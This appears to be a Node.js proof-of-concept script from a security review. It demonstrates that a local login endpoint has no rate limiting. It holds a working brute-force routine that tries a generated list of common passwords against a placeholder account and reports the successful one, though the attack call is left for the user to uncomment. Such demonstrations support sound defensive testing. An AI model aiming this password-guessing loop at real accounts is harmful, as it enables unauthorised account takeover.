#!/usr/bin/env node
/**
 * Rate Limiting Bypass Demonstration
 * 
 * This script demonstrates the lack of rate limiting on authentication endpoints
 * and shows how brute force attacks can be executed.
 */

const http = require('http');
const fs = require('fs');
const path = require('path');

const TARGET_EMAIL = 'target@example.com';
const BASE_URL = 'http://localhost:3333';

/**
 * Send a login request
 */
function sendLoginRequest(password) {
  return new Promise((resolve, reject) => {
    const postData = JSON.stringify({
      email: TARGET_EMAIL,
      password: password
    });

    const options = {
      hostname: 'localhost',
      port: 3333,
      path: '/api/auth/login',
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
        'Content-Length': Buffer.byteLength(postData)
      }
    };

    const req = http.request(options, (res) => {
      let data = '';
      res.on('data', chunk => data += chunk);
      res.on('end', () => {
        resolve({
          status: res.statusCode,
          body: JSON.parse(data)
        });
      });
    });

    req.on('error', reject);
    req.write(postData);
    req.end();
  });
}

/**
 * Execute brute force attack
 */
async function bruteForceAttack(passwords) {
  const results = [];
  
  console.log('Starting brute force attack...');
  console.log(`Target: ${TARGET_EMAIL}`);
  console.log(`Total attempts: ${passwords.length}`);
  console.log();
  
  let successCount = 0;
  let failedCount = 0;
  
  for (let i = 0; i < passwords.length; i++) {
    const password = passwords[i];
    const result = await sendLoginRequest(password);
    
    if (result.status === 200) {
      console.log(`[SUCCESS] Password found: ${password}`);
      successCount++;
    } else if (result.status === 401) {
      console.log(`[FAILED] ${i + 1}/${passwords.length} - ${password}`);
      failedCount++;
    } else {
      console.log(`[ERROR] Status: ${result.status} - ${JSON.stringify(result.body)}`);
    }
  }
  
  console.log();
  console.log('='.repeat(50));
  console.log(`Results: ${successCount} success, ${failedCount} failed`);
  
  return results;
}

/**
 * Generate password list for testing
 */
function generatePasswordList() {
  const commonPasswords = [
    'password',
    '123456',
    'admin123',
    'qwerty',
    'letmein',
    'welcome1',
    'monkey123',
    'passw0rd',
    'password1',
    'testing123'
  ];
  
  // Add some variations
  const variations = [];
  for (const pwd of commonPasswords) {
    variations.push(pwd);
    variations.push(pwd.toUpperCase());
    variations.push(pwd + '!');
    variations.push(pwd + '123');
  }
  
  return variations;
}

/**
 * Display attack statistics
 */
function displayAttackStats(passwords) {
  console.log('='.repeat(50));
  console.log('BRUTE FORCE ATTACK DEMONSTRATION');
  console.log('='.repeat(50));
  console.log();
  
  console.log('VULNERABILITY: No rate limiting on authentication endpoints');
  console.log();
  
  console.log('Attack Parameters:');
  console.log(`  Target: ${TARGET_EMAIL}`);
  console.log(`  Total passwords to try: ${passwords.length}`);
  console.log(`  Attack speed: ~${passwords.length} requests per ${passwords.length} seconds`);
  console.log();
  
  console.log('Expected behavior WITHOUT rate limiting:');
  console.log('  - All requests will be processed');
  console.log('  - No delays between attempts');
  console.log('  - No account lockout');
  console.log();
  
  console.log('Expected behavior WITH rate limiting:');
  console.log('  - After ~5-10 requests: 429 Too Many Requests');
  console.log('  - Account temporarily locked');
  console.log('  - Logging of suspicious activity');
  console.log();
}

/**
 * Main execution
 */
async function main() {
  const passwords = generatePasswordList();
  displayAttackStats(passwords);
  
  console.log();
  console.log('='.repeat(50));
  console.log('To run the attack, uncomment the bruteForceAttack call');
  console.log('and ensure the target account exists.');
  console.log('='.repeat(50));
  console.log();
  
  // Note: Don't actually run the attack automatically
  console.log('UNCOMMENT THE NEXT LINE TO EXECUTE THE ATTACK:');
  console.log('// await bruteForceAttack(passwords);');
}

main().catch(console.error);
